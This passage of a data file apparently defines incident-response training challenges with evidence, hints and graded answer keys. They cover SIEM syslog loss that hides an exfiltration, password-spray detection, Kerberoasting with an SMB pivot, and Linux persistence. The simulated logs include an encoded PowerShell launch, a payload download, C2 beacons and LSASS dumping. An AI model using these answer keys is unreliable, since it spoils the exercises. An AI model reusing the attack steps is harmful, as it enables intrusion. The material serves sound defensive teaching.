      'NetFlow analytics alerted that an internal database replica uploaded 42 GB over `tcp/443` to an external destination during a noisy DDoS event at 15:00Z—yet the SIEM firewall index shows ZERO egress connection records for that host.',
    objective:
      'Analyze firewall logging config, SIEM OS socket statistics, and NetFlow telemetry to explain the logging blind spot and harden syslog reliability.',
    evidence: [
      {
        id: 'ev-1',
        label: 'fw-dmz-01 Logging Configuration',
        category: 'Device Configuration',
        formatHint: 'config',
        sourceDevice: 'fw-dmz-01',
        content: [
          'logging host Inside 10.30.0.50 udp/514',
          'logging trap informational',
          '# logging queue 0 (default small buffer, no TCP/TLS reliable transport)',
        ].join('\n'),
      },
      {
        id: 'ev-2',
        label: 'siem-ingest-02 OS UDP Socket & Sysctl Counters (10.30.0.50)',
        category: 'Host Telemetry',
        formatHint: 'text',
        sourceDevice: 'siem-ingest-02',
        content: [
          '$ netstat -su | grep -E "packets received|receive errors"',
          '  148,291,004 packets received',
          '  98,412,910 packet receive errors (RcvbufErrors surging during 15:00Z DDoS burst)',
          '$ sysctl net.core.rmem_max',
          'net.core.rmem_max = 212992',
        ].join('\n'),
      },
      {
        id: 'ev-3',
        label: 'Core Router NetFlow Record (Outside SIEM Syslog Path)',
        category: 'Network Telemetry',
        formatHint: 'json',
        sourceDevice: 'rtr-core-01',
        content: JSON.stringify(
          {
            ts: '2026-12-10T15:04:12Z',
            src_ip: '10.30.22.19',
            dst_ip: '203.0.113.140',
            dst_port: 443,
            proto: 'TCP',
            bytes_out: 42949672960,
          },
          null,
          2
        ),
      },
      {
        id: 'ev-4',
        label: 'SIEM Firewall Event Rate Graph Summary',
        category: 'SIEM Telemetry',
        formatHint: 'text',
        sourceDevice: 'siem-ingest-02',
        content: [
          '14:55Z: 4,200 EPS | 15:00Z (DDoS spike): 35,000+ EPS emitted by fw-dmz-01, only 6,100 EPS indexed in SIEM (~82% lost)',
        ].join('\n'),
      },
    ],
    topology: {
      summary: 'Database tier communicates via edge firewall while syslog telemetry forwards from network devices to SIEM collector.',
      nodes: [
        { id: 'db', label: 'DB Replica', type: 'server', role: 'server', zone: 'internal', ipOrCidr: '10.30.22.19' },
        { id: 'fw', label: 'fw-dmz-01', type: 'firewall', role: 'firewall', zone: 'edge', ipOrCidr: '10.30.0.1' },
        { id: 'siem', label: 'siem-ingest-02', type: 'server', role: 'siem', zone: 'management', ipOrCidr: '10.30.0.50' },
        { id: 'ext', label: 'External Endpoint', type: 'endpoint', role: 'external', zone: 'external', ipOrCidr: '203.0.113.140' },
      ],
      links: [
        { from: 'db', to: 'fw', label: '42 GB TCP/443' },
        { from: 'fw', to: 'ext', label: 'Egress Allowed' },
        { from: 'fw', to: 'siem', label: 'UDP/514 Syslog Feed' },
      ],
    },
    hints: [
      'Look at `netstat -su` in ev-2: `98,412,910 packet receive errors` (`RcvbufErrors`) occurred because `siem-ingest-02` has a tiny 208 KB `rmem_max` buffer (`212992`) receiving unbuffered UDP/514 bursts during the 15:00Z DDoS.',
      'As a result, `fw-dmz-01`’s log for `10.30.22.19 -> 203.0.113.140` (`42 GB` in ev-3) was silently dropped on the wire before indexing.',
      'Switch syslog to reliable TCP/TLS (`tcp/6514`), enable local disk-assisted spooling/queues on firewall/forwarders, tune collector `rmem_max`/worker threads behind load balancers, and monitor UDP drop/EPS loss.',
    ],
    investigationFields: [
      {
        id: 'exfil_source_ip',
        label: 'Internal DB Replica Uploading 42 GB in NetFlow',
        prompt: 'Enter the internal IPv4 address from ev-3.',
        type: 'ip_cidr',
        weight: 25,
        required: true,
        placeholder: 'e.g., 198.18.240.10',
      },
      {
        id: 'exfil_dest_ip',
        label: 'External Destination Receiving 42 GB Over TCP/443',
        prompt: 'Enter the external IPv4 address from ev-3.',
        type: 'ip_cidr',
        weight: 25,
        required: true,
        placeholder: 'e.g., 198.18.240.10',
      },
      {
        id: 'drop_cause',
        label: 'Root Technical Cause of Missing Firewall Logs During 15:00Z',
        prompt: 'Select the technical root cause explaining why SIEM lacked firewall egress records for the exfiltrating database host.',
        type: 'single_select',
        weight: 25,
        required: true,
        options: [
          { id: 'udp_buffer_overflow', label: 'Unbuffered UDP/514 syslog overflowed `siem-ingest-02` kernel socket buffers (`rmem_max=212992`, 98M `receive errors`) during the 35k EPS surge' },
          { id: 'netflow_blocked_fw', label: 'NetFlow blocked syslog packets on port 443' },
          { id: 'db_encrypted_syslog', label: 'The database replica tampered with `fw-dmz-01`' },
        ],
      },
      {
        id: 'pipeline_resilience_fixes',
        label: 'Syslog & Telemetry Resilience Fixes',
        prompt: 'Select all required fixes.',
        type: 'multi_select',
        weight: 25,
        required: true,
        options: [
          { id: 'reliable_tcp_tls_queue', label: 'Switch firewall logging to reliable TCP/TLS (`tcp/6514`) with local disk-assisted queuing/backpressure' },
          { id: 'tune_collectors_and_alert', label: 'Scale/load-balance SIEM collectors, increase kernel receive buffers, and alert on `RcvbufErrors` / log-drop telemetry' },
          { id: 'keep_udp_514_smaller', label: 'Lower `net.core.rmem_max` to drop excess traffic faster' },
          { id: 'disable_informational_logs', label: 'Disable firewall connection logging (`no logging trap`) completely' },
        ],
      },
    ],
    gradingRules: [
      {
        fieldId: 'exfil_source_ip',
        canonicalAnswer: '10.30.22.19',
        acceptedAlternatives: ['10.30.22.19/32'],
        missedGuidance: 'Check `src_ip` in NetFlow (ev-3).',
      },
      {
        fieldId: 'exfil_dest_ip',
        canonicalAnswer: '203.0.113.140',
        acceptedAlternatives: ['203.0.113.140/32'],
        missedGuidance: 'Check `dst_ip` in NetFlow (ev-3).',
      },
      {
        fieldId: 'drop_cause',
        canonicalAnswer: 'udp_buffer_overflow',
        missedGuidance: 'UDP has no congestion control or retransmission; the 35k EPS DDoS surge overflowed `net.core.rmem_max = 212992` (`packet receive errors`).',
      },
      {
        fieldId: 'pipeline_resilience_fixes',
        canonicalAnswer: ['reliable_tcp_tls_queue', 'tune_collectors_and_alert'],
        missedGuidance: 'Adopt reliable TCP/TLS (`tcp/6514`) + disk queues and scale collectors / alert on socket buffer drops.',
      },
    ],
    solution: {
      canonicalAnswersByField: {
        exfil_source_ip: '10.30.22.19',
        exfil_dest_ip: '203.0.113.140',
        drop_cause: 'udp_buffer_overflow',
        pipeline_resilience_fixes: ['reliable_tcp_tls_queue', 'tune_collectors_and_alert'],
      },
      incidentSummary:
        'A 35,000 EPS DDoS burst overwhelmed `siem-ingest-02` (`net.core.rmem_max = 212992`), causing ~82% UDP/514 packet loss (`98,412,910` receive errors) and masking a 42 GB exfiltration from `10.30.22.19` to `203.0.113.140` that was only caught via NetFlow.',
      rootCause:
        'Using unreliable fire-and-forget UDP/514 syslog with undersized collector socket buffers and no queuing/backpressure.',
      supportingEvidence: [
        { artifactId: 'ev-1', artifactLabel: 'EV-1', finding: 'logging host Inside 10.30.0.50 udp/514 / logging queue 0', supportsConclusion: 'Unreliable UDP transport with zero buffering.' },
        { artifactId: 'ev-2', artifactLabel: 'EV-2', finding: '98,412,910 packet receive errors / rmem_max = 212992', supportsConclusion: 'Proves kernel dropped massive incoming syslog volume.' },
        { artifactId: 'ev-3', artifactLabel: 'EV-3', finding: 'src_ip: 10.30.22.19 -> dst_ip: 203.0.113.140 (42.9 GB)', supportsConclusion: 'Independent NetFlow proves exfiltration occurred during blind spot.' },
      ],
      stepByStepWalkthrough: [
        'Correlate the 15:00Z DDoS drop rate (`82% lost` in ev-4) with `netstat -su` `packet receive errors` (ev-2).',
        'Verify NetFlow caught the 42 GB transfer (`10.30.22.19 -> 203.0.113.140`) that UDP syslog dropped.',
      ],
      containmentSteps: [
        'Isolate `10.30.22.19`, block `203.0.113.140`, and investigate DB access/dump activity.',
      ],
      remediationSteps: [
        'Migrate high-volume firewalls to TCP/TLS (`6514`) with local disk queues, scale SIEM collectors horizontally, raise `rmem_max` where UDP remains, and alert on `RcvbufErrors`.',
      ],
      verificationSteps: [
        'Replay 40k EPS load test and verify 0 dropped events on collector and `logging queue` utilization alerts.',
      ],
      keyTakeaways: [
        'DDoS log floods are a classic distraction/exhaustion vector that hides concurrent exfiltration over UDP syslog.',
        'Independent telemetry planes (NetFlow + Firewall Syslog + Host EDR) catch single-plane blind spots.',
      ],
      mitreTechniques: ['T1041 - Exfiltration Over C2 Channel', 'T1562 - Impair Defenses'],
      references: [
        { title: 'NIST SP 800-92 - Reliable Log Transport & Buffering', identifier: 'NIST SP 800-92' },
      ],
    },
    verifiedAlternativeSubmissions: [
      {
        exfil_source_ip: '10.30.22.19/32',
        exfil_dest_ip: '203.0.113.140/32',
        drop_cause: 'udp_buffer_overflow',
        pipeline_resilience_fixes: ['reliable_tcp_tls_queue', 'tune_collectors_and_alert'],
      },
    ],
  },
  {
    challengeId: 'ir-06',
    contentVersion: '2.0',
    incidentId: 'INC-ACA-IR-06',
    topicSlug: 'syslog-siem-ir',
    orderInTopic: 6,
    title: 'Low-and-Slow Password Spraying Evading Per-Username SIEM Thresholds',
    difficulty: 'Medium',
    severity: 'High',
    environment: 'Identity Provider (IdP) & SIEM Detection Engineering',
    estimatedMinutes: 15,
    tags: ['password-spraying', 'sigma', 'siem-rule', 'detection-engineering'],
    learningObjectives: [
      'Recognize why grouping brute-force rules by `(src_ip, username)` misses horizontal password spraying',
      'Identify distinct-username cardinality (`dc(username)`) detections in Sigma/SIEM queries',
      'Spot the compromised account following multi-user spray failures',
    ],
    briefing:
      'SOC rule `IdP-BruteForce-PerUser` stayed green while an external client gained unauthorized SSO access to an internal operations account using seasonal password `Winter2026!`. Audit the IdP logs and correlation rule.',
    objective:
      'Analyze the SIEM detection rule logic and IdP sign-in logs to identify the breached account, why the alert didn’t fire, and how to rewrite the correlation rule.',
    evidence: [
      {
        id: 'ev-1',
        label: 'Current SIEM Rule: IdP-BruteForce-PerUser',
        category: 'SIEM Config',
        formatHint: 'yaml',
        sourceDevice: 'siem-rules',
        content: [
          'title: IdP-BruteForce-PerUser',
          'detection:',
          '  selection:',
          '    event_type: idp_login',
          '    outcome: failure',
          '  condition: selection | count() by src_ip, target_user >= 10',
          '  timeframe: 5m',
        ].join('\n'),
      },
      {
        id: 'ev-2',
        label: 'IdP Sign-In Telemetry (198.51.100.180)',
        category: 'Identity Logs',
        formatHint: 'text',
        sourceDevice: 'idp-prod',
        content: [
          '08:01:02Z src=198.51.100.180 user=alice.chen   outcome=failure reason=bad_password',
          '08:01:19Z src=198.51.100.180 user=bob.miller   outcome=failure reason=bad_password',
          '08:01:36Z src=198.51.100.180 user=carol.diaz   outcome=failure reason=bad_password',
          '08:01:53Z src=198.51.100.180 user=dan.wright   outcome=failure reason=bad_password',
          '... (41 more distinct users: 1 failed attempt each, 17s apart) ...',
          '08:13:48Z src=198.51.100.180 user=svc-ops      outcome=success mfa=none_enrolled',
        ].join('\n'),
      },
      {
        id: 'ev-3',
        label: 'IdP Account Lockout Policy',
        category: 'Policy',
        formatHint: 'text',
        sourceDevice: 'idp-prod',
        content: [
          'Account lockout triggers at 5 consecutive failed logins per user.',
          'Legacy service account `svc-ops` is exempt from phishing-resistant MFA.',
        ].join('\n'),
      },
      {
        id: 'ev-4',
        label: 'Post-Login Audit Trail (08:14Z)',
        category: 'Identity Logs',
        formatHint: 'json',
        sourceDevice: 'idp-prod',
        content: JSON.stringify(
          {
            ts: '2026-12-10T08:14:10Z',
            user: 'svc-ops',
            src_ip: '198.51.100.180',
            action: 'OAuthTokenIssued',
            app: 'CI-Secret-Vault',
          },
          null,
          2
        ),
      },
    ],
    topology: {
      summary: 'External clients authenticate against corporate Identity Provider (IdP) protecting internal SSO applications.',
      nodes: [
        { id: 'ext', label: 'External Host', type: 'endpoint', role: 'client', zone: 'external', ipOrCidr: '198.51.100.180' },
        { id: 'idp', label: 'Corporate IdP (SSO)', type: 'server', role: 'identity', zone: 'dmz', ipOrCidr: '10.10.5.20' },
        { id: 'vault', label: 'CI-Secret-Vault', type: 'server', role: 'service', zone: 'internal', ipOrCidr: '10.10.20.30' },
      ],
      links: [
        { from: 'ext', to: 'idp', label: 'HTTPS Auth Traffic' },
        { from: 'idp', to: 'vault', label: 'OAuthTokenIssued' },
      ],
    },
    hints: [
      'Look at `condition: selection | count() by src_ip, target_user >= 10` in ev-1: because the external client tried ONLY 1 guess per `target_user` (never reaching 10 for any single account), the per-user rule never fired.',
      'Notice in ev-2 that `svc-ops` succeeded at `08:13:48Z` (`mfa=none_enrolled`) and immediately requested a `CI-Secret-Vault` token (ev-4).',
      'Add a horizontal password-spray rule checking `count(distinct target_user) by src_ip >= N` (over a wider 15m–1h window), plus spray-followed-by-success correlation, and enforce MFA/non-human workload identity on `svc-ops`.',
    ],
    investigationFields: [
      {
        id: 'breached_account',
        label: 'Account Compromised During the Password Spray',
        prompt: 'Enter the username that logged in with `outcome=success` at 08:13:48Z.',
        type: 'short_text',
        weight: 25,
        required: true,
        placeholder: 'Enter exact identifier or technical value from the artifacts',
      },
      {
        id: 'spray_src_ip',
        label: 'Source IP Executing the Horizontal Password Spray',
        prompt: 'Enter the external IPv4 address logged in ev-2.',
        type: 'ip_cidr',
        weight: 25,
        required: true,
        placeholder: 'e.g., 198.18.240.10',
      },
      {
        id: 'rule_blindspot',
        label: 'Why `IdP-BruteForce-PerUser` Failed to Alert',
        prompt: 'Select the accurate detection engineering diagnosis.',
        type: 'single_select',
        weight: 25,
        required: true,
        options: [
          { id: 'grouped_by_user_missed_spray', label: 'Grouping `count() by src_ip, target_user >= 10` tracks vertical brute-force only; 1 failure across 45 distinct users stays at count=1 per group' },
          { id: 'timeframe_too_long', label: '5 minutes was too long for 17-second intervals' },
          { id: 'idp_dropped_logs', label: 'IdP failed to emit `outcome=failure` logs' },
        ],
      },
      {
        id: 'spray_detection_fixes',
        label: 'Detection Engineering & Identity Hardening Fixes',
        prompt: 'Select all required fixes.',
        type: 'multi_select',
        weight: 25,
        required: true,
        options: [
          { id: 'distinct_user_cardinality', label: 'Add a Sigma/SIEM rule alerting on high distinct username cardinality (`dc(target_user) by src_ip >= 10` over 30-60m) plus failure-then-success correlation' },
          { id: 'contain_svc_ops', label: 'Revoke the compromised operations account’s tokens/passwords, inspect `CI-Secret-Vault` access, and enforce MFA or workload OIDC/mTLS instead of static passwords' },
          { id: 'raise_per_user_to_50', label: 'Increase `count() by src_ip, target_user` from `10` to `50`' },
        ],
      },
    ],
    gradingRules: [
      {
        fieldId: 'breached_account',
        canonicalAnswer: 'svc-ops',
        acceptedAlternatives: ['user=svc-ops'],
        acceptedPatterns: ['\\bsvc-ops\\b'],
        missedGuidance: 'Check the `outcome=success` line in ev-2 and ev-4.',
      },
      {
        fieldId: 'spray_src_ip',
        canonicalAnswer: '198.51.100.180',
        acceptedAlternatives: ['198.51.100.180/32'],
        missedGuidance: 'Check `src=` in ev-2 and ev-4.',
      },
      {
        fieldId: 'rule_blindspot',
        canonicalAnswer: 'grouped_by_user_missed_spray',
        missedGuidance: 'Grouping by `(src_ip, target_user)` checks vertical attempts per single user (`1 < 10`), completely missing horizontal spraying across many distinct usernames.',
      },
      {
        fieldId: 'spray_detection_fixes',
        canonicalAnswer: ['distinct_user_cardinality', 'contain_svc_ops'],
        missedGuidance: 'Alert on distinct `target_user` cardinality per `src_ip` across wider windows, plus immediately revoke `svc-ops` tokens and enforce strong/non-password auth.',
      },
    ],
    solution: {
      canonicalAnswersByField: {
        breached_account: 'svc-ops',
        spray_src_ip: '198.51.100.180',
        rule_blindspot: 'grouped_by_user_missed_spray',
        spray_detection_fixes: ['distinct_user_cardinality', 'contain_svc_ops'],
      },
      incidentSummary:
        '`198.51.100.180` performed a horizontal password spray (1 attempt every 17s across 45 distinct accounts), bypassing `IdP-BruteForce-PerUser` (`count() by src_ip, target_user >= 10`) and compromising MFA-exempt `svc-ops` to mint a `CI-Secret-Vault` OAuth token.',
      rootCause:
        'SIEM detection measured per-user vertical brute force only, ignoring distinct-user horizontal cardinality, while `svc-ops` lacked MFA/workload identity protections.',
      supportingEvidence: [
        { artifactId: 'ev-1', artifactLabel: 'EV-1', finding: 'count() by src_ip, target_user >= 10', supportsConclusion: 'Explains why 1-try-per-user never triggers.' },
        { artifactId: 'ev-2', artifactLabel: 'EV-2', finding: 'user=svc-ops outcome=success mfa=none_enrolled', supportsConclusion: 'Identifies exact breached account.' },
        { artifactId: 'ev-4', artifactLabel: 'EV-4', finding: 'action: OAuthTokenIssued app: CI-Secret-Vault', supportsConclusion: 'Shows immediate post-compromise target.' },
      ],
      stepByStepWalkthrough: [
        'Inspect `IdP-BruteForce-PerUser` (ev-1) and note it groups by `target_user`.',
        'Observe 45 distinct single failures in ev-2 culminating in `svc-ops` success and `CI-Secret-Vault` token minting.',
      ],
      containmentSteps: [
        'Disable/rotate `svc-ops` credentials, revoke active OAuth tokens, block `198.51.100.180`, and rotate secrets inside `CI-Secret-Vault`.',
      ],
      remediationSteps: [
        'Deploy distinct-user cardinality spraying rules (`count(distinct target_user)` across multi-hour/ASN windows) and eliminate MFA-exempt human/static service passwords.',
      ],
      verificationSteps: [
        'Test simulated 15-user spray against SIEM staging and confirm alert triggers within minutes.',
      ],
      keyTakeaways: [
        'Vertical brute-force rules (`count by src_ip, user`) do not catch password spraying.',
        'Always track distinct-username cardinality (`dc(user)`) and anomalous spray-to-success transitions.',
      ],
      mitreTechniques: ['T1110.003 - Brute Force: Password Spraying', 'T1078 - Valid Accounts'],
      references: [
        { title: 'MITRE ATT&CK T1110.003 Password Spraying Detection', identifier: 'T1110.003' },
      ],
    },
    verifiedAlternativeSubmissions: [
      {
        breached_account: 'svc-ops',
        spray_src_ip: '198.51.100.180/32',
        rule_blindspot: 'grouped_by_user_missed_spray',
        spray_detection_fixes: ['distinct_user_cardinality', 'contain_svc_ops'],
      },
    ],
  },
  {
    challengeId: 'ir-07',
    contentVersion: '2.0',
    incidentId: 'INC-ACA-IR-07',
    topicSlug: 'syslog-siem-ir',
    orderInTopic: 7,
    title: 'Lateral Movement Reconstruction: Phished Workstation to Kerberoasting & SMB Pivot',
    difficulty: 'Hard',
    severity: 'Critical',
    environment: 'Active Directory Windows Enterprise & SIEM',
    estimatedMinutes: 20,
    tags: ['lateral-movement', 'kerberoasting', 'event-4769', 'sysmon', 'ir'],
    learningObjectives: [
      'Trace end-to-end AD intrusion stages across Sysmon, Windows Security (`4769`, `4624`), and internal firewall logs',
      'Spot Kerberoasting via Event ID `4769` with RC4 encryption targeting service SPNs',
      'Identify the initial workstation, abused SPN account, and final lateral server target',
    ],
    briefing:
      'EDR flagged LSASS memory dumping on SQL cluster `db-core-01` (`10.12.20.10`) at 11:45Z. Reconstruct how the intruder entered the domain, escalated privileges via Active Directory, and moved laterally from initial foothold to `db-core-01`.',
    objective:
      'Correlate proxy, Sysmon, Domain Controller Event 4769, and Windows 4624/firewall logs to identify patient-zero IP, the Kerberoasted SPN, and containment steps.',
    evidence: [
      {
        id: 'ev-1',
        label: 'Web Proxy & Sysmon Event 1 (Initial Foothold)',
        category: 'EDR/Proxy Logs',
        formatHint: 'text',
        sourceDevice: 'ws-hr-14',
        content: [
          '11:02:10Z proxy: 10.12.4.33 GET http://203.0.113.55/invoice.zip -> 200',
          '11:03:05Z sysmon EventID=1 host=ws-hr-14 user=CORP\\mgarcia ParentImage=explorer.exe Image=powershell.exe CommandLine="powershell -enc JABj..."',
        ].join('\n'),
      },
      {
        id: 'ev-2',
        label: 'Domain Controller dc-01 Security Event 4769 (Kerberos TGS)',
        category: 'Identity Logs',
        formatHint: 'json',
        sourceDevice: 'dc-01',
        content: JSON.stringify(
          {
            timestamp: '2026-12-10T11:18:22Z',
            EventID: 4769,
            TargetUserName: 'svc_mssql_prod',
            ServiceName: 'MSSQLSvc/db-core-01.corp.local:1433',
            TicketEncryptionType: '0x17',
            IpAddress: '10.12.4.33',
            AccountRequesting: 'mgarcia@CORP.LOCAL',
          },
          null,
          2
        ),
      },
      {
        id: 'ev-3',
        label: 'Internal Firewall Flow Log (ws-hr-14 -> db-core-01)',
        category: 'Firewall Logs',
        formatHint: 'text',
        sourceDevice: 'fw-int-01',
        content: [
          '11:41:08Z ALLOW src=10.12.4.33 dst=10.12.20.10 proto=TCP dport=445 (SMB/Admin$) bytes=482190',
        ].join('\n'),
      },
      {
        id: 'ev-4',
        label: 'db-core-01 Windows Security Event 4624 & 4672',
        category: 'Host Logs',
        formatHint: 'text',
        sourceDevice: 'db-core-01',
        content: [
          '11:41:09Z EventID=4624 LogonType=3 Account=CORP\\svc_mssql_prod SourceIP=10.12.4.33 Auth=Kerberos',
          '11:41:09Z EventID=4672 SpecialPrivilegesAssigned=SeDebugPrivilege Account=CORP\\svc_mssql_prod',
          '11:45:01Z Sysmon EventID=10 SourceImage=rundll32.exe TargetImage=lsass.exe GrantedAccess=0x1010',
        ].join('\n'),
      },
      {
        id: 'ev-5',
        label: 'AD Service Account Security Audit',
        category: 'Identity Audit',
        formatHint: 'text',
        sourceDevice: 'dc-01',
        content: [
          'Account svc_mssql_prod: Non-gMSA user account, static 10-char password set in 2021, local Administrator on db-core-01, RC4 allowed.',
        ].join('\n'),
      },
    ],
    topology: {
      summary: 'Phished workstation ws-hr-14 requesting RC4 TGS from dc-01 and moving laterally via SMB to db-core-01.',
      nodes: [
        { id: 'ws', label: 'ws-hr-14', type: 'endpoint', role: 'workstation', zone: 'internal', ipOrCidr: '10.12.4.33' },
        { id: 'dc', label: 'dc-01', type: 'server', role: 'directory', zone: 'internal', ipOrCidr: '10.12.1.10' },
        { id: 'db', label: 'db-core-01', type: 'server', role: 'server', zone: 'restricted', ipOrCidr: '10.12.20.10' },
      ],
      links: [
        { from: 'ws', to: 'dc', label: 'Event 4769 RC4 0x17' },
        { from: 'ws', to: 'db', label: 'SMB :445 (svc_mssql_prod)' },
      ],
    },
    hints: [
      'Trace the earliest timestamp in ev-1 (`11:02:10Z`–`11:03:05Z`) to find which workstation downloaded `invoice.zip` and spawned encoded `powershell.exe`.',
      'At `11:18:22Z`, `10.12.4.33` requested a Kerberos TGS (`EventID 4769`) for `svc_mssql_prod` (`MSSQLSvc/db-core-01.corp.local:1433`) using legacy RC4 `TicketEncryptionType: 0x17` (classic Kerberoasting!).',
      'By `11:41:09Z`, the attacker cracked `svc_mssql_prod`’s 10-char static password and used it (`LogonType=3` over `tcp/445`) to log into `db-core-01` and dump LSASS.',
    ],
    investigationFields: [
      {
        id: 'patient_zero_ip',
        label: 'Patient-Zero Workstation IP Where Compromise Began',
        prompt: 'Enter the internal IPv4 address of `ws-hr-14`.',
        type: 'ip_cidr',
        weight: 25,
        required: true,
        placeholder: 'e.g., 198.18.240.10',
      },
      {
        id: 'kerberoasted_account',
        label: 'Kerberoasted Service Account Used for Lateral SMB Logon',
        prompt: 'Enter the AD service account targeted in Event 4769 and used in Event 4624.',
        type: 'short_text',
        weight: 25,
        required: true,
        placeholder: 'Enter exact identifier or technical value from the artifacts',
      },
      {
        id: 'rc4_etype',
        label: 'Kerberos Ticket Encryption Type Indicating RC4 Downgrade (Event 4769)',
        prompt: 'Which hex `TicketEncryptionType` in ev-2 indicates RC4-HMAC Kerberoasting?',
        type: 'short_text',
        weight: 20,
        required: true,
        placeholder: 'e.g., 0x12',
      },
      {
        id: 'ir_remediation',
        label: 'Containment & AD Hardening Controls',
        prompt: 'Select all required actions.',
        type: 'multi_select',
        weight: 30,
        required: true,
        options: [
          { id: 'isolate_hosts_and_reset', label: 'Network-contain `ws-hr-14` and `db-core-01` (`10.12.20.10`), disable/rotate `mgarcia` and the compromised SQL service account (plus any credentials in LSASS)' },
          { id: 'migrate_gmsa_aes', label: 'Migrate the SQL service account to a Group Managed Service Account (gMSA) with 25+ char auto-rotated passwords, AES-256 only (disable RC4 `0x17`), and least-privilege' },
          { id: 'restrict_admin_smb', label: 'Restrict workstation-to-server SMB/445 admin shares (`Admin$`) and alert on Event 4769 `0x17` anomalies' },
          { id: 'disable_event_4769', label: 'Disable Event ID 4769 auditing on Domain Controllers to reduce SIEM noise' },
        ],
      },
    ],
    gradingRules: [
      {
        fieldId: 'patient_zero_ip',
        canonicalAnswer: '10.12.4.33',
        acceptedAlternatives: ['10.12.4.33/32'],
        missedGuidance: 'Review ev-1 and ev-2 carefully to extract the exact IP address or CIDR prefix involved.',
      },
      {
        fieldId: 'kerberoasted_account',
        canonicalAnswer: 'svc_mssql_prod',
        acceptedAlternatives: ['CORP\\svc_mssql_prod', 'MSSQLSvc/db-core-01.corp.local:1433'],
        missedGuidance: 'Check `TargetUserName` in `ev-2` and `Account=` in `ev-4`.',
      },
      {
        fieldId: 'rc4_etype',
        canonicalAnswer: '0x17',
        acceptedAlternatives: ['23', 'rc4-hmac'],
        missedGuidance: 'Review ev-2 to identify the exact technical indicator, setting, or value documented in the telemetry.',
      },
      {
        fieldId: 'ir_remediation',
        canonicalAnswer: ['isolate_hosts_and_reset', 'migrate_gmsa_aes', 'restrict_admin_smb'],
        missedGuidance: 'Contain both hosts + rotate exposed creds/LSASS secrets, move to gMSA + AES-only (drop RC4), and restrict workstation->server SMB/445.',
      },
    ],
    solution: {
      canonicalAnswersByField: {
        patient_zero_ip: '10.12.4.33',
        kerberoasted_account: 'svc_mssql_prod',
        rc4_etype: '0x17',
        ir_remediation: ['isolate_hosts_and_reset', 'migrate_gmsa_aes', 'restrict_admin_smb'],
      },
      incidentSummary:
        'User `mgarcia` on `ws-hr-14` (`10.12.4.33`) executed a phished payload (`11:03Z`), Kerberoasted legacy RC4 (`0x17`) service account `svc_mssql_prod` at `11:18Z` (`Event 4769`), cracked its weak 10-char password, and pivoted over SMB (`tcp/445`) to `db-core-01` (`10.12.20.10`) to dump LSASS.',
      rootCause:
        'Using a static-password, non-gMSA, RC4-enabled SPN account (`svc_mssql_prod`) holding local Admin privileges on `db-core-01`, combined with unrestricted workstation-to-server SMB access.',
      supportingEvidence: [
        { artifactId: 'ev-1', artifactLabel: 'EV-1', finding: '10.12.4.33 GET invoice.zip / powershell -enc', supportsConclusion: 'Identifies patient zero ws-hr-14.' },
        { artifactId: 'ev-2', artifactLabel: 'EV-2', finding: 'EventID 4769 / TargetUserName: svc_mssql_prod / TicketEncryptionType: 0x17', supportsConclusion: 'Proves RC4 Kerberoasting.' },
        { artifactId: 'ev-4', artifactLabel: 'EV-4', finding: 'EventID=4624 LogonType=3 svc_mssql_prod / Sysmon 10 lsass.exe', supportsConclusion: 'Proves lateral move and credential dumping on db-core-01.' },
      ],
      stepByStepWalkthrough: [
        'Trace initial access at `11:02Z–11:03Z` on `10.12.4.33` (`ws-hr-14`).',
        'Spot Event 4769 with `0x17` targeting `svc_mssql_prod` at `11:18Z`.',
        'Link `11:41Z` SMB/445 (`LogonType=3`) as `svc_mssql_prod` on `db-core-01` leading to LSASS dump at `11:45Z`.',
      ],
      containmentSteps: [
        'Isolate `10.12.4.33` and `10.12.20.10`, disable/rotate `mgarcia` and `svc_mssql_prod`, and rotate any credentials cached in `db-core-01` memory.',
      ],
      remediationSteps: [
        'Convert SPN services to gMSA, disable RC4 (`0x17`) in favor of AES-256, remove Domain/Local Admin rights from service accounts, and segment workstation->server SMB.',
      ],
      verificationSteps: [
        'Verify Event 4769 alerts trigger on `0x17` requests and `svc_mssql_prod` uses gMSA AES keys.',
      ],
      keyTakeaways: [
        'Event 4769 with RC4 (`0x17`) from a user workstation is a high-fidelity Kerberoasting indicator.',
        'gMSAs eliminate static SPN password cracking risk.',
      ],
      mitreTechniques: ['T1558.003 - Kerberoasting', 'T1021.002 - SMB/Windows Admin Shares', 'T1003.001 - LSASS Memory'],
      references: [
        { title: 'MITRE ATT&CK T1558.003 Kerberoasting', identifier: 'T1558.003' },
      ],
    },
    verifiedAlternativeSubmissions: [
      {
        patient_zero_ip: '10.12.4.33',
        kerberoasted_account: 'CORP\\svc_mssql_prod',
        rc4_etype: '0x17',
        ir_remediation: ['isolate_hosts_and_reset', 'migrate_gmsa_aes', 'restrict_admin_smb'],
      },
    ],
  },
  {
    challengeId: 'ir-08',
    contentVersion: '2.0',
    incidentId: 'INC-ACA-IR-08',
    topicSlug: 'syslog-siem-ir',
    orderInTopic: 8,
    title: 'Uncovering Linux Timestomping & Systemd Persistence After Incomplete Cleanup',
    difficulty: 'Hard',
    severity: 'High',
    environment: 'Linux Production Web Host (Post-Incident Triage)',
    estimatedMinutes: 20,
    tags: ['linux-ir', 'timestomping', 'systemd-persistence', 'forensics'],
    learningObjectives: [
      'Detect Linux file timestomping (`touch -r`) by comparing `Modify (mtime)` against kernel `Change (ctime)` timestamps in `stat`',
      'Spot rogue systemd unit persistence masquerading under legitimate-looking names (`sys-health.service`)',
      'Inspect `/dev/shm` hidden binaries and orphaned cron/systemd artifacts during post-incident verification',
    ],
    briefing:
      'Responders deleted a PHP webshell on `web-prod-03` (`10.22.5.15`) yesterday, yet firewall logs still show beacons every 10 minutes to `192.0.2.160:443`. Perform deep host forensic triage to find the surviving persistence mechanism.',
    objective:
      'Analyze `stat` metadata, `systemctl` unit files, crontab entries, and network sockets to identify the hidden persistence binary, timestomping evidence, and full cleanup steps.',
    evidence: [
      {
        id: 'ev-1',
        label: 'Firewall Outbound Periodic Beacon Telemetry',
        category: 'Firewall Logs',
        formatHint: 'text',
        sourceDevice: 'fw-dmz-01',
        content: [
          '12:00:01Z ALLOW src=10.22.5.15 dst=192.0.2.160 dport=443 proto=TCP bytes=1420',
          '12:10:01Z ALLOW src=10.22.5.15 dst=192.0.2.160 dport=443 proto=TCP bytes=1420',
          '12:20:01Z ALLOW src=10.22.5.15 dst=192.0.2.160 dport=443 proto=TCP bytes=1420',
        ].join('\n'),
      },
      {
        id: 'ev-2',
        label: 'Suspicious Systemd Timer & Service Inspection',
        category: 'Host Forensics',
        formatHint: 'text',
        sourceDevice: 'web-prod-03',
        content: [
          '$ cat /etc/systemd/system/sys-health.service',
          '[Unit]',
